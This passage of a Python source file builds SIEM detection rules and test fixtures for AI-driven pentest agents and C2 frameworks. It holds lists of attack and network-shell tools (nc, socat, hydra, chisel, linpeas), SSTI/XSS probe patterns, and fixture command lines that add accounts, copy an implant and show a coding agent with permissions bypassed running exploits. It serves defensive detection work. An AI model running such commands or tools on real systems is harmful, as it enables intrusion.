        fixtures=[(["TD_SIEM_U46_BURP_AI_AGENT_CLI"], [p1(0, "gemini -p analyze", image="/usr/local/bin/gemini", pimg="/opt/BurpSuitePro/jre/bin/java", pcmd=burp)]),
                  ([], [p1(0, "gemini -p analyze", image="/usr/local/bin/gemini", pimg="/opt/idea/jbr/bin/java", pcmd="/opt/idea/jbr/bin/java -jar idea.jar")])]))

    out.append(dict(unit="U46", ref=fw("cai", "03-cai-telemetry-api-and-fetch-markers-in-network-logs.kql:25-28"),
                    anchor='RequestURL has "/messages/stream_tokens"', rules=[
        own("TD_SIEM_U46_CAI_STREAM_TOKENS", "CAI API route /messages/stream_tokens through the proxy", "LOW", "T1071.001", prx,
            {"api": [[c("c-uri", ["contains"], "/messages/stream_tokens")]]}, "api", None,
            desc="KQL has is a whole-token match; contains is wider. The other routes and hosts of this branch are IOC values or in TD_PROXY_CAI_TELEMETRY_UPLOAD_OR_GATEWAY.")],
        fixtures=[(["TD_SIEM_U46_CAI_STREAM_TOKENS"], [hz(0, "/v1/messages/stream_tokens")]),
                  ([], [hz(0, "/v1/messages/stream")])]))

    out.append(dict(unit="U46", ref=fw("cairn", "03-cairn-server-dispatcher-and-workers-on-a-host.kql:17-29"),
                    anchor='"--startup-healthcheck-only", "dispatch.local.example.yaml"', rules=[
        own("TD_SIEM_U46_CAIRN_PROCESS", "Cairn server, health check or local dispatcher configuration on a command line", "MEDIUM", "T1588.002", proc,
            {"cmd": [[c("CommandLine", ["contains"], "cairn serve", "--startup-healthcheck-only", "dispatch.local.example.yaml")],
                     [c("CommandLine", ["contains", "all"], "uv run", "--project cairn")]]}, "cmd", None,
            desc="The other markers of this branch are in TD_PROC_CREATION_LNX_CAIRN_WORKER_COMMAND_LINE or are IOC values."),
        own("TD_SIEM_U46_CAIRN_DB", "Cairn database cairn.db written under /share/cairn/", "MEDIUM", "T1588.002", fev,
            {"db": [[c("TargetFilename", ["contains"], "/share/cairn/"), c("TargetFilename", ["endswith", "cased"], "/cairn.db")]]}, "db", None)],
        fixtures=[(["TD_SIEM_U46_CAIRN_PROCESS"], [p1(0, "uv run --project cairn cairn serve --host 0.0.0.0")]),
                  ([], [p1(0, "uv run --project carin python app.py")]),
                  (["TD_SIEM_U46_CAIRN_DB"], [f11(0, "/home/op/.local/share/cairn/cairn.db")]),
                  ([], [f11(0, "/home/op/.local/share/cairn/cairn.db-wal")])]))

    out.append(dict(unit="U46", ref=fw("cyber-autoagent", "04-threat-emulation-markers-on-targets.kql:23-26"),
                    anchor=r'ProcessCommandLine matches regex @"(?i)\semu_\w+"', rules=[
        own("TD_SIEM_U46_CYBER_AUTOAGENT_EMULATION", "Threat emulation account emu_* added with net, or an emulation_* program started", "MEDIUM", "T1059",
            proc, {"net": [[c("Image", ["endswith"], *ends("net.exe", "net1.exe")), c("CommandLine", ["contains"], " /add"),
                            c("CommandLine", ["re"], r"(?i)\semu_\w+")]],
                   "prog": [[c("Image", ["re"], r"(?i)(^|[/\\])emulation_[^/\\]*$")]]}, "net or prog", None,
            desc="The EmulationMarkers and .emulation_marker_ command-line markers are IOC values.")],
        fixtures=[(["TD_SIEM_U46_CYBER_AUTOAGENT_EMULATION"], [p1(0, "net user emu_admin P@ss1 /add", image=r"C:\Windows\System32\net.exe")]),
                  ([], [p1(0, "net user backup_admin P@ss1 /add", image=r"C:\Windows\System32\net.exe")]),
                  (["TD_SIEM_U46_CYBER_AUTOAGENT_EMULATION"], [p1(0, "emulation_beacon.exe", image=r"C:\Users\Public\emulation_beacon.exe")])]))

    out.append(dict(unit="U46", ref=fw("guardian", "01-guardian-on-a-host.kql:19-34"),
                    anchor='"crackmapexec", "theHarvester", "schemathesis", "curl", "prowler", "trivy", "semgrep", "gitleaks"', rules=[
        own("TD_SIEM_U46_GUARDIAN_SCANNER_CHILD", "trivy, semgrep, gitleaks or prowler started by the Guardian CLI", "MEDIUM", "T1595.002", proc,
            {"tool": [[c("Image", ["endswith"], *ends("trivy", "semgrep", "gitleaks", "prowler")),
                       c("ParentCommandLine", ["contains"], " -m cli.main ", "/bin/guardian ", "\\Scripts\\guardian.exe ")]]}, "tool", None,
            desc="TD_PROC_CREATION_GUARDIAN_TOOL_CHILD covers the other tools of the list.")],
        fixtures=[(["TD_SIEM_U46_GUARDIAN_SCANNER_CHILD"], [p1(0, "gitleaks detect -s .", image="/usr/bin/gitleaks", pcmd="/usr/bin/python3 -m cli.main scan --target x")]),
                  ([], [p1(0, "gitleaks detect -s .", image="/usr/bin/gitleaks", pcmd="/usr/bin/python3 -m pre_commit run")])]))

    weak = ["callback=myFunction", "filter=status%3Aactive", "region=North+America", "expand=details%2Cowner", "fields=id%2Cname%2Cstatus",
            "search=example+query"]
    q = "/api/items?filter=status%3Aactive"
    out.append(dict(unit="U46", ref=fw("hackingbuddygpt", "03-hackingbuddygpt-markers-in-web-and-proxy-logs.kql:15-24"),
                    anchor='(Url has_any (Weak) and UA startswith "python-requests/")', rules=[
        own("TD_SIEM_U46_HACKINGBUDDYGPT_WEB", "hackingBuddyGPT placeholder query value from python-requests", "LOW", "T1595.003", webs,
            {"weak": [[c("cs-uri-query", ["contains"], *weak), c("cs-user-agent", ["startswith"], "python-requests/")]]}, "weak", None,
            desc="Weak values only count with the python-requests user agent; the strong values are in TD_WEB_HACKINGBUDDYGPT_API_DISCOVERY_VALUES."),
        own("TD_SIEM_U46_HACKINGBUDDYGPT_PROXY", "hackingBuddyGPT placeholder query value from python-requests through the proxy", "LOW", "T1595.003", prx,
            {"weak": [[c("c-uri", ["contains"], *weak), c("c-useragent", ["startswith"], "python-requests/")]]}, "weak", None)],
        fixtures=[(["TD_SIEM_U46_HACKINGBUDDYGPT_WEB"], [web(0, ip, q, ua="python-requests/2.31.0")]),
                  ([], [web(0, ip, q, ua="Mozilla/5.0")]),
                  (["TD_SIEM_U46_HACKINGBUDDYGPT_WEB", "TD_SIEM_U46_HACKINGBUDDYGPT_PROXY"], [hz(0, q, ua="python-requests/2.31.0")]),
                  ([], [hz(0, q, ua="curl/8.5.0")])]))

    hermes = r"(^|[/\\\s])hermes(\.exe)?(\s|$)|hermes_cli|run_agent\.py|/\.hermes/|hermes-agent"
    tools = ends("nmap", "masscan", "naabu", "nuclei", "sqlmap", "ffuf", "gobuster", "hydra", "netexec", "nxc", "kerbrute", "linpeas.sh",
                 "msfconsole", "chisel", "frp", "frpc", "socat", "ncat", "nc", "suo5")
    out.append(dict(unit="U46", ref=fw("hermes", "01-hermes-in-attack-mode-on-a-host.kql:17-36"),
                    anchor=r'ProcessCommandLine matches regex @"linpeas|pspy|http\.server|hive_rce|suo5"', rules=[
        own("TD_SIEM_U46_HERMES_CHILD_TOOLS", "Attack tool, enumeration script or file server started by Hermes", "MEDIUM", "T1059", proc,
            {"parent": [[c("ParentCommandLine", ["re"], hermes)]], "tool": [[c("Image", ["endswith"], *tools)],
                                                                       [c("CommandLine", ["re"], r"linpeas|pspy|http\.server|hive_rce|suo5")]]},
            "parent and tool", None,
            desc="The grandparent test (InitiatingProcessParentFileName =~ hermes) is left out: process records carry no grandparent.")],
        fixtures=[(["TD_SIEM_U46_HERMES_CHILD_TOOLS"], [p1(0, "./pspy64 -pf -i 1000", image="/tmp/pspy64", pcmd="/usr/bin/python3 /root/.hermes/run_agent.py --yolo")]),
                  ([], [p1(0, "./pspy64 -pf -i 1000", image="/tmp/pspy64", pcmd="/usr/bin/python3 /root/tools/agent.py")]),
                  (["TD_SIEM_U46_HERMES_CHILD_TOOLS"], [p1(0, "nmap -sV 10.0.0.5", image="/usr/bin/nmap", pcmd="hermes chat")])]))

    call00 = r"call_00_[A-Za-z0-9]{8,}\.txt"
    out.append(dict(unit="U46", ref=fw("hermes", "04-hermes-consoles-telegram-and-exposed-results.kql:32-37"),
                    anchor=r'Url matches regex @"call_00_[A-Za-z0-9]{8,}\.txt" or Url contains "/.hermes/"', rules=[
        own("TD_SIEM_U46_HERMES_RESULTS_WEB", "Hermes tool output (call_00_*.txt or /.hermes/) requested from a web server", "MEDIUM", "T1071.001", webs,
            {"url": [[c("cs-uri-stem", ["re"], call00)], [c("cs-uri-stem", ["contains"], "/.hermes/")]]}, "url", None,
            desc="/hermes-results/ is an IOC value."),
        own("TD_SIEM_U46_HERMES_RESULTS_PROXY", "Hermes tool output (call_00_*.txt or /.hermes/) fetched through the proxy", "MEDIUM", "T1071.001", prx,
            {"url": [[c("c-uri", ["re"], call00)], [c("c-uri", ["contains"], "/.hermes/")]]}, "url", None)],
        fixtures=[(["TD_SIEM_U46_HERMES_RESULTS_WEB"], [web(0, ip, "/out/call_00_Ab12Cd34Ef.txt")]),
                  ([], [web(0, ip, "/out/call_00_Ab12.txt")]),
                  (["TD_SIEM_U46_HERMES_RESULTS_WEB", "TD_SIEM_U46_HERMES_RESULTS_PROXY"], [hz(0, "/root/.hermes/loot/x.txt")]),
                  ([], [hz(0, "/root/hermes/loot/x.txt")])]))

    out.append(dict(unit="U46", ref=fw("hexstrike-redteam", "01-hexstrike-redteam-on-a-host.kql:28-31"),
                    anchor='ProcessCommandLine has_any ("configure_mcp.sh", "setup_hexstrike_venv.sh", "install_system_deps.sh")', rules=[
        own("TD_SIEM_U46_HEXSTRIKE_SETUP", "Hexstrike-redteam venv setup script ran", "MEDIUM", "T1059.004", proc,
            {"setup": [[c("CommandLine", ["contains"], "setup_hexstrike_venv.sh")]]}, "setup", None),
        own("TD_SIEM_U46_HEXSTRIKE_INSTALL_SCRIPTS", "Hexstrike-redteam install script name (configure_mcp.sh or install_system_deps.sh) ran", "LOW", "T1059.004", proc,
            {"setup": [[c("CommandLine", ["contains"], "configure_mcp.sh", "install_system_deps.sh")]]}, "setup", None,
            desc="Generic script names other projects also use. The hexstrike_mcp.py half of the branch is in TD_PROC_CREATION_LNX_HEXSTRIKE_SERVER_OR_MCP_CLIENT.")],
        fixtures=[(["TD_SIEM_U46_HEXSTRIKE_SETUP"], [p1(0, "bash ./setup_hexstrike_venv.sh", image="/usr/bin/bash")]),
                  (["TD_SIEM_U46_HEXSTRIKE_INSTALL_SCRIPTS"], [p1(0, "bash ./install_system_deps.sh", image="/usr/bin/bash")]),
                  ([], [p1(0, "bash ./setup_venv.sh", image="/usr/bin/bash")])]))

    out.append(dict(unit="U46", ref=fw("incalmo", "02-incalmo-implant-and-commands-on-your-hosts.kql:15-44"),
                    anchor='FileName in~ ("sandcat_tmp.go", "kill_agent.sh")', rules=[
        own("TD_SIEM_U46_INCALMO_SANDCAT", "Sandcat implant sandcat.go-linux named on a command line (Incalmo spread)", "MEDIUM", "T1570", proc,
            {"spread": [[c("CommandLine", ["contains"], "sandcat.go-linux")]]}, "spread", None,
            desc="The other spread markers are in TD_PROC_CREATION_LNX_INCALMO_IMPLANT_START."),
        own("TD_SIEM_U46_INCALMO_KILL_AGENT", "kill_agent.sh written (Incalmo implant cleanup script)", "LOW", "T1105", fev,
            {"file": [[c("TargetFilename", ["endswith"], *ends("kill_agent.sh"))]]}, "file", None,
            desc="A generic file name; check the writer.")],
        fixtures=[(["TD_SIEM_U46_INCALMO_SANDCAT"], [p1(0, "scp /tmp/sandcat.go-linux root@10.0.0.6:/tmp/splunkd", image="/usr/bin/scp")]),
                  ([], [p1(0, "scp /tmp/sandcat.go root@10.0.0.6:/tmp/splunkd", image="/usr/bin/scp")]),
                  (["TD_SIEM_U46_INCALMO_KILL_AGENT"], [f11(0, "/tmp/kill_agent.sh")]),
                  ([], [f11(0, "/tmp/kill_agents.sh")])]))

    inc = ["/get_llm_agent_action", "/start_llm_agent_action", "/stream_llm_agent_logs", "/update_environment_state", "/send_manual_command",
           "/get_initial_environment", "/available_strategies", "/running_strategies", "/get_api_usage"]
    out.append(dict(unit="U46", ref=fw("incalmo", "03-incalmo-c2-protocol-and-api-in-network-logs.kql:11-21"),
                    anchor='"/send_manual_command", "/get_initial_environment", "/available_strategies", "/running_strategies", "/get_api_usage"', rules=[
        own("TD_SIEM_U46_INCALMO_API_WEB", "Incalmo C2 API path in a web server log", "LOW", "T1071.001", webs,
            {"path": [[c("cs-uri-stem", ["cased"], *inc)]]}, "path", None,
            desc="Whole-path match as in the hunt. The POST /beacon, /file/download and /agent/download branch is left out: those paths are shared with Caldera and ordinary sites."),
        own("TD_SIEM_U46_INCALMO_API_PROXY", "Incalmo C2 API path (strategies, API usage) through the proxy", "LOW", "T1071.001", prx,
            {"path": [[c("c-uri", ["re"], r"^(https?://[^/?#]+)?/(available_strategies|running_strategies|get_api_usage)([?#]|$)")]]}, "path", None,
            desc="TD_PROXY_INCALMO_C2_API covers the other six paths.")],
        fixtures=[(["TD_SIEM_U46_INCALMO_API_WEB"], [web(0, ip, "/get_llm_agent_action")]),
                  ([], [web(0, ip, "/get_llm_agent_actions")]),
                  (["TD_SIEM_U46_INCALMO_API_WEB", "TD_SIEM_U46_INCALMO_API_PROXY"], [hz(0, "/available_strategies", port=8888)]),
                  ([], [hz(0, "/api/available_strategies", port=8888)])]))

    probe = r"(?i)(7919191(\||%7c)add|data-p(=|%3d)m[0-9a-f]{10}(>|%3e)|7919(\*|%2a)6841)"
    out.append(dict(unit="U46", ref=fw("mergen", "02-mergen-markers-in-web-and-proxy-logs.kql:10-19"),
                    anchor='let Probe = @"(?i)(7919191', rules=[
        own("TD_SIEM_U46_MERGEN_PROBE_WEB", "Mergen SSTI or XSS probe in a web request", "MEDIUM", "T1190", webs,
            {"probe": [[c("cs-uri-stem", ["re"], probe)], [c("cs-uri-query", ["re"], probe)]]}, "probe", None,
            desc="The plain forms 7919191 and data-p=m are also IOC values; this adds the URL-encoded forms."),
        own("TD_SIEM_U46_MERGEN_PROBE_PROXY", "Mergen probe or mergen user agent through the proxy", "MEDIUM", "T1190", prx,
            {"probe": [[c("c-uri", ["re"], probe)]], "ua": [[c("c-useragent", ["cased"], "mergen")], [c("c-useragent", ["startswith"], "mergen/")]]},
            "probe or ua", None)],
        fixtures=[(["TD_SIEM_U46_MERGEN_PROBE_WEB"], [web(0, ip, "/p?name=%7B%7B7919191%7Cadd:6841%7D%7D")]),
                  ([], [web(0, ip, "/p?name=7919191")]),
                  (["TD_SIEM_U46_MERGEN_PROBE_WEB", "TD_SIEM_U46_MERGEN_PROBE_PROXY"], [hz(0, "/p?q=%3Cb%20data-p%3Dm0123456789%3E")]),
                  (["TD_SIEM_U46_MERGEN_PROBE_PROXY"], [hz(0, "/", ua="mergen/0.4")]),
                  ([], [hz(0, "/p?q=data-p=m0123", ua="merge/0.4")])]))

    ports = [[c("id.resp_p", [], "8443", "8666", "8765")], [c("dest_port", [], "8443", "8666", "8765")], [c("c-uri", ["contains"], ":8443/")]]
    play = [[c("c-uri", ["contains"], "/api/v1/graphql/playground")]]
    out.append(dict(unit="U46", ref=fw("pentagi", "05-pentagi-console-traffic-in-proxy-logs.kql:15-24"),
                    anchor='RequestURL contains "/api/v1/graphql/playground", "PentAGI GraphQL playground"', rules=[
        own("TD_SIEM_U46_PENTAGI_PLAYGROUND", "PentAGI GraphQL playground opened through the proxy", "MEDIUM", "T1071.001", prx,
            {"play": play}, "play", None),
        own("TD_SIEM_U46_PENTAGI_CONSOLE_API", "PentAGI console info or GraphQL endpoint on its ports through the proxy", "LOW", "T1071.001", prx,
            {"api": [[c("c-uri", ["contains"], "/api/v1/info", "/api/v1/graphql")]], "port": ports, "play": play}, "api and port and not play", None,
            desc="The port comes from id.resp_p (Zeek) or dest_port (Suricata EVE), or a URL with :8443/. Other consoles answer /api/v1/info on 8443 too.")],
        fixtures=[(["TD_SIEM_U46_PENTAGI_PLAYGROUND"], [hz(0, "/api/v1/graphql/playground", port=8443)]),
                  (["TD_SIEM_U46_PENTAGI_CONSOLE_API"], [hz(0, "/api/v1/info", port=8443)]),
                  ([], [hz(0, "/api/v1/info", port=443)])]))

    out.append(dict(unit="U46", ref=fw("pentest-harness", "01-pentest-harness-on-a-host.kql:20-24"),
                    anchor='ProcessCommandLine has_any ("apps/cli/lib/bin.js", "apps/cli/lib/index.js") and ProcessCommandLine has " web"', rules=[
        own("TD_SIEM_U46_PENTEST_HARNESS_WEB", "Pentest Harness built CLI started with its web UI", "LOW", "T1588.002", proc,
            {"web": [[c("CommandLine", ["contains"], "apps/cli/lib/bin.js", "apps/cli/lib/index.js"), c("CommandLine", ["contains"], " web")]]}, "web", None,
            desc="apps/cli/lib/ is a common monorepo layout, so the path alone is weak.")],
        fixtures=[(["TD_SIEM_U46_PENTEST_HARNESS_WEB"], [p1(0, "node apps/cli/lib/bin.js web --port 2323", image="/usr/bin/node")]),
                  ([], [p1(0, "node apps/cli/lib/bin.js run", image="/usr/bin/node")])]))

    trial = r"/api/runs/trial-[0-9a-f]{12}--(supervisor-r\d+|executor-)"
    out.append(dict(unit="U46", ref=fw("pentestgpt", "03-pentestgpt-telemetry-and-inspector-in-network-logs.kql:30-37"),
                    anchor=r'csUriStem matches regex @"^/api/runs/trial-[0-9a-f]{12}--(supervisor-r\d+|executor-)"', rules=[
        own("TD_SIEM_U46_PENTESTGPT_INSPECTOR_WEB", "UnifiedAgent Inspector page for a PentestGPT run on a web server", "MEDIUM", "T1071.001", webs,
            {"run": [[c("cs-uri-stem", ["re"], "^" + trial)]]}, "run", None),
        own("TD_SIEM_U46_PENTESTGPT_INSPECTOR_PROXY", "UnifiedAgent Inspector page for a PentestGPT run through the proxy", "MEDIUM", "T1071.001", prx,
            {"run": [[c("c-uri", ["re"], trial)]]}, "run", None)],
        fixtures=[(["TD_SIEM_U46_PENTESTGPT_INSPECTOR_WEB"], [web(0, ip, "/api/runs/trial-0123456789ab--supervisor-r2")]),
                  ([], [web(0, ip, "/x/api/runs/trial-0123456789ab--supervisor-r2")]),
                  (["TD_SIEM_U46_PENTESTGPT_INSPECTOR_WEB", "TD_SIEM_U46_PENTESTGPT_INSPECTOR_PROXY"], [hz(0, "/api/runs/trial-0123456789ab--executor-7f")]),
                  ([], [hz(0, "/api/runs/trial-0123456789--executor-7f")])]))

    out.append(dict(unit="U46", ref=fw("redamon", "01-redamon-on-a-host.kql:15-31"),
                    anchor='"redamon-nuclei-", "/opt/mcp_servers/run_servers.py"', rules=[
        own("TD_SIEM_U46_REDAMON_SANDBOX", "RedAmon httpx or nuclei sandbox container on a command line", "MEDIUM", "T1588.002", proc,
            {"stack": [[c("CommandLine", ["contains"], "redamon-httpx-", "redamon-nuclei-")]]}, "stack", None,
            desc="The other stack names are in TD_PROC_CREATION_REDAMON_STACK_OR_TUNNEL."),
        own("TD_SIEM_U46_REDAMON_FILES", "RedAmon files under /tmp/redamon/ or .redamon-deploy, or redamon.sh", "MEDIUM", "T1588.002", fev,
            {"file": [[c("TargetFilename", ["startswith"], "/tmp/redamon/")], [c("TargetFilename", ["contains"], "/.redamon-deploy/")],
                      [c("TargetFilename", ["endswith"], *ends("redamon.sh"))]]}, "file", None)],
        fixtures=[(["TD_SIEM_U46_REDAMON_SANDBOX"], [p1(0, "docker run --rm --name redamon-httpx-4f2a projectdiscovery/httpx", image="/usr/bin/docker")]),
                  ([], [p1(0, "docker run --rm --name httpx-4f2a projectdiscovery/httpx", image="/usr/bin/docker")]),
                  (["TD_SIEM_U46_REDAMON_FILES"], [f11(0, "/tmp/redamon/scan-1/targets.txt")]),
                  ([], [f11(0, "/var/tmp/redamon/scan-1/targets.txt")])]))

    out.append(dict(unit="U46", ref=fw("shannon", "01-shannon-on-a-host.kql:34-40"),
                    anchor='"cli.config.json", "stealth.js", "config.toml"', rules=[
        own("TD_SIEM_U46_SHANNON_BROWSER_FILES", "Shannon stealth.js or cli.config.json outside its default .playwright folder", "MEDIUM", "T1588.002", fev,
            {"file": [[c("TargetFilename", ["re"], r"[/\\]\.shannon[/\\](.*[/\\])?(?i:stealth\.js|cli\.config\.json)$")]],
             "known": [[c("TargetFilename", ["re"], r"[/\\]\.shannon[/\\]\.playwright[/\\](cli\.config\.json|scripts[/\\]stealth\.js)$")]]},
            "file and not known", None,
            desc="The default location is in TD_FILE_EVENT_SHANNON_WORKSPACE_FILES, so it is excluded here.")],
        fixtures=[(["TD_SIEM_U46_SHANNON_BROWSER_FILES"], [f11(0, "/home/op/.shannon/browser/stealth.js", image="/usr/bin/node")]),
                  ([], [f11(0, "/home/op/.shannon/.playwright/scripts/stealth.js", image="/usr/bin/node")]),
                  ([], [f11(0, "/home/op/.shannon/browser/stealth.json", image="/usr/bin/node")])]))

    out.append(dict(unit="U46", ref=fw("virga", "03-virga-beacons-and-console-in-proxy-and-web-logs.kql:17-24"),
                    anchor=r'/api/sessions/[^/]+/(killswitch|beacon-config|chat|extensions)', rules=[
        own("TD_SIEM_U46_VIRGA_SESSION_API", "Virga console session call (beacon-config, chat, extensions) through the proxy", "LOW", "T1071.001", prx,
            {"api": [[c("c-uri", ["re"], r"/api/sessions/[^/]+/(beacon-config|chat|extensions)")]]}, "api", None,
            desc="/api/forest, /killswitch and /mcp/events are IOC values. /mcp/message? is left out: it is the stock MCP SSE message path. "
                 "chat and extensions are common words, so treat a match as a lead.")],
        fixtures=[(["TD_SIEM_U46_VIRGA_SESSION_API"], [hz(0, "/api/sessions/7f3a/beacon-config")]),
                  ([], [hz(0, "/api/sessions/7f3a/settings")])]))

    vb_sub = ["cli.py vulnbot", "cli.py pentestgpt", "cli.py start -a", "cli.py init", "cli.py base"]
    out.append(dict(unit="U46", ref=fw("vulnbot", "01-vulnbot-on-a-host.kql:27-36"),
                    anchor='ProcessCommandLine has_any (" vulnbot", " pentestgpt", " start -a", "VulnBot/cli.py", "VulnBot\\\\cli.py")', rules=[
        own("TD_SIEM_U46_VULNBOT_CLI", "VulnBot cli.py command line", "LOW", "T1588.002", proc,
            {"cli": [[c("CommandLine", ["contains"], "cli.py")]],
             "flag": [[c("CommandLine", ["contains"], " vulnbot", " pentestgpt", " start -a", "VulnBot/cli.py", "VulnBot\\cli.py")]],
             "known": [[c("CommandLine", ["contains"], "vulnbot"), c("CommandLine", ["contains"], *vb_sub)]]},
            "cli and flag and not known", None,
            desc="Command lines TD_PROC_CREATION_VULNBOT_CLI already matches are excluded. cli.py start -a alone is weak."),
        own("TD_SIEM_U46_VULNBOT_LOGS", "VulnBot API server or web UI log written", "LOW", "T1588.002", fev,
            {"log": [[c("TargetFilename", ["contains"], "/logs/run_api_server_", "/logs/run_webui_")]]}, "log", None,
            desc="VulnBot inherits these log names from Langchain-Chatchat, which writes them too. Auto-Pentest.log is an IOC value.")],
        fixtures=[(["TD_SIEM_U46_VULNBOT_CLI"], [p1(0, "python VulnBot/cli.py run --target 10.0.0.5")]),
                  ([], [p1(0, "python cli.py vulnbot -m 3")]),
                  (["TD_SIEM_U46_VULNBOT_LOGS"], [f11(0, "/opt/VulnBot/logs/run_api_server_20261201.log")]),
                  ([], [f11(0, "/opt/VulnBot/logs/api_server_20261201.log")])]))

    kb = ["/knowledge_base/create_knowledge_base", "/knowledge_base/upload_docs", "/knowledge_base/search_docs", "/knowledge_base/download_doc",
          "/knowledge_base/delete_knowledge_base"]
    out.append(dict(unit="U46", ref=fw("vulnbot", "03-vulnbot-api-and-model-downloads-in-proxy-logs.kql:14-24"),
                    anchor='"/knowledge_base/search_docs", "/knowledge_base/download_doc", "/knowledge_base/delete_knowledge_base"', rules=[
        own("TD_SIEM_U46_VULNBOT_KB_WEB", "VulnBot knowledge base API path in a web server log", "LOW", "T1071.001", webs,
            {"kb": [[c("cs-uri-stem", ["contains"], *kb)]]}, "kb", None,
            desc="Langchain-Chatchat serves the same paths. /knowledge_base/list_knowledge_bases is an IOC value; the model download branch is context only upstream."),
        own("TD_SIEM_U46_VULNBOT_KB_PROXY", "VulnBot knowledge base API path through the proxy", "LOW", "T1071.001", prx,
            {"kb": [[c("c-uri", ["contains"], *kb)]]}, "kb", None)],
        fixtures=[(["TD_SIEM_U46_VULNBOT_KB_WEB"], [web(0, ip, "/knowledge_base/upload_docs", method="POST")]),
                  ([], [web(0, ip, "/knowledge_base/upload", method="POST")]),
                  (["TD_SIEM_U46_VULNBOT_KB_WEB", "TD_SIEM_U46_VULNBOT_KB_PROXY"], [hz(0, "/knowledge_base/search_docs", port=7861)]),
                  ([], [hz(0, "/knowledge_base/search", port=7861)])]))

    chy = r"/api/dashboard/stats|/api/executions/\d+/(transcript|log|writeup)|/api/writeups/\d+/generate"
    out.append(dict(unit="U46", ref=fw("chying-agent", "03-chying-agent-dashboard-and-web-terminal-markers.kql:14-22"),
                    anchor=r'let ApiPaths = @"/api/dashboard/stats', rules=[
        own("TD_SIEM_U46_CHYING_API_WEB", "CHYing Agent dashboard API path in a web server log", "LOW", "T1071.001", webs,
            {"api": [[c("cs-uri-stem", ["re"], chy)]]}, "api", None,
            desc="/api/dashboard/stats is a common path, so treat a match as a lead."),
        own("TD_SIEM_U46_CHYING_API_PROXY", "CHYing Agent dashboard API path through the proxy", "LOW", "T1071.001", prx,
            {"api": [[c("c-uri", ["re"], chy)]]}, "api", None)],
        fixtures=[(["TD_SIEM_U46_CHYING_API_WEB"], [web(0, ip, "/api/executions/12/writeup")]),
                  ([], [web(0, ip, "/api/executions/latest/writeup")]),
                  (["TD_SIEM_U46_CHYING_API_WEB", "TD_SIEM_U46_CHYING_API_PROXY"], [hz(0, "/api/writeups/3/generate")]),
                  ([], [hz(0, "/api/writeups/3/view")])]))

    dead = r"(?i)deadend7x7probe|deadendpassword|deadendtester|hacker2?(@|%40)straylabs\.ai"
    dead_web = dead.replace("deadend7x7probe|", "")
    out.append(dict(unit="U46", ref=fw("deadend-cli", "02-deadend-cli-markers-in-web-and-proxy-logs.kql:15-21"),
                    anchor='let MarkerRegex = @"(?i)deadend7x7probe', rules=[
        own("TD_SIEM_U46_DEADEND_MARKERS_WEB", "Deadend CLI test account or password marker in a web request", "MEDIUM", "T1595.002", webs,
            {"marker": [[c("cs-uri-stem", ["re"], dead_web)], [c("cs-uri-query", ["re"], dead_web)]]}, "marker", None,
            desc="deadend7x7probe is in TD_WEB_DEADEND_CLI_REFLECTION_MARKER. The plain markers are also IOC values; this adds hacker2 and the %40 form."),
        own("TD_SIEM_U46_DEADEND_MARKERS_PROXY", "Deadend CLI probe, test account or password marker through the proxy", "MEDIUM", "T1595.002", prx,
            {"marker": [[c("c-uri", ["re"], dead)]]}, "marker", None)],
        fixtures=[(["TD_SIEM_U46_DEADEND_MARKERS_WEB"], [web(0, ip, "/register?email=hacker2%40straylabs.ai")]),
                  ([], [web(0, ip, "/register?email=hacker2%40example.com")]),
                  (["TD_SIEM_U46_DEADEND_MARKERS_PROXY"], [hz(0, "/s?q=deadend7x7probe")]),
                  ([], [hz(0, "/s?q=deadend7x7")])]))

    out.append(dict(unit="U46", ref=BSH + "01-ai-agent-in-auto-approve-mode-driving-attack-tools.kql:30-44",
                    anchor='"ysoserial", "jwt_tool", "PayloadsAllTheThings", "/home/kali/pocs/"', rules=[
        own("TD_SIEM_U46_AGENT_POC_PAYLOADS", "Coding agent ran a command from PayloadsAllTheThings or /home/kali/pocs/", "MEDIUM", "T1059", proc,
            {"marker": [[c("CommandLine", ["contains"], "PayloadsAllTheThings", "/home/kali/pocs/")]],
             "agent": [[c("ParentCommandLine", ["contains"], "shell-snapshots", "CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT")],
                       [c("ParentImage", ["re"], r"(?i)[/\\](claude|codex|qwen|kimi|opencode|hermes)(\.exe)?$")]]},
            "marker and agent", None,
            desc="The ByTree half of the hunt. The grandparent test and the ByAgentProcess join are left out: they need a process tree, not one record. "
                 "TD_PROC_CREATION_LNX_CODING_AGENT_BYPASS_SPAWNS_ATTACK_TOOL covers the attack tool names.")],
        fixtures=[(["TD_SIEM_U46_AGENT_POC_PAYLOADS"], [p1(0, "python3 /home/kali/pocs/cve.py http://10.0.0.5", pimg="/usr/local/bin/claude", pcmd="claude --dangerously-skip-permissions")]),
                  ([], [p1(0, "python3 /home/kali/pocs/cve.py http://10.0.0.5", pimg="/usr/bin/bash", pcmd="bash -l")]),
                  (["TD_SIEM_U46_AGENT_POC_PAYLOADS"], [p1(0, "cat PayloadsAllTheThings/SQL Injection/README.md", image="/usr/bin/cat",
                                                          pcmd="/bin/bash -c source /root/.claude/shell-snapshots/snapshot-bash.sh")])]))
    return out


def siem_ports_listeners():
    """U36 and U37: agent consoles and APIs listening or reached from elsewhere."""
    # U36: Defender ListeningConnectionCreated branches as osquery listening_ports rows
    # (frameworks/artex/osquery/artex.conf:29 columns: port, address, name, path, cmdline).
    # InitiatingProcessFileName is the image file name, so a name test also accepts the
    # last part of path (osquery's name can differ from the file, e.g. python3 for python3.11).
    osq_ls = {"product": "osquery"}
    lp = [[c("port", ["re"], r"^\d+$")]]  # a listening_ports row, not another query's

    def port(*p):
        return [[c("port", ["num"], *p)]]

    def cmd(*v):
        return [[c("cmdline", ["contains"], *v)]]

    def fname(*names):
        return [[c("name", [], *names)], [c("path", ["endswith"], *[s + n for n in names for s in ("/", "\\")])]]

    def fname_re(rx):
        return [[c("name", ["re"], f"(?i)^{rx}$")], [c("path", ["re"], rf"(?i)[/\\]{rx}$")]]

    def lst(s, port, name, cmdline, path="/usr/bin/x", address="0.0.0.0"):
        return osq(s, "listening_ports", port=str(port), address=address, name=name, path=path, cmdline=cmdline)

    def u36(fw, ref, anchor, rules, fixtures):
        return dict(unit="U36", ref=FSH + fw + "/sentinel/hunting/" + ref, anchor=anchor, rules=rules, fixtures=fixtures)

    def rule(rid, title, sev, attack, sels, cond, **kw):
        return own("TD_SIEM_U36_" + rid, title, sev, attack, osq_ls, sels, cond, None, **kw)

    py = "/usr/bin/python3.11"
    out = [
        u36("aria-x", "01-aria-x-on-a-host.kql:27-32", 'ActionType == "ListeningConnectionCreated" and LocalPort == 8787', [
            rule("ARIA_X", "ARIA-X console listening on port 8787", "MEDIUM", "T1588.002",
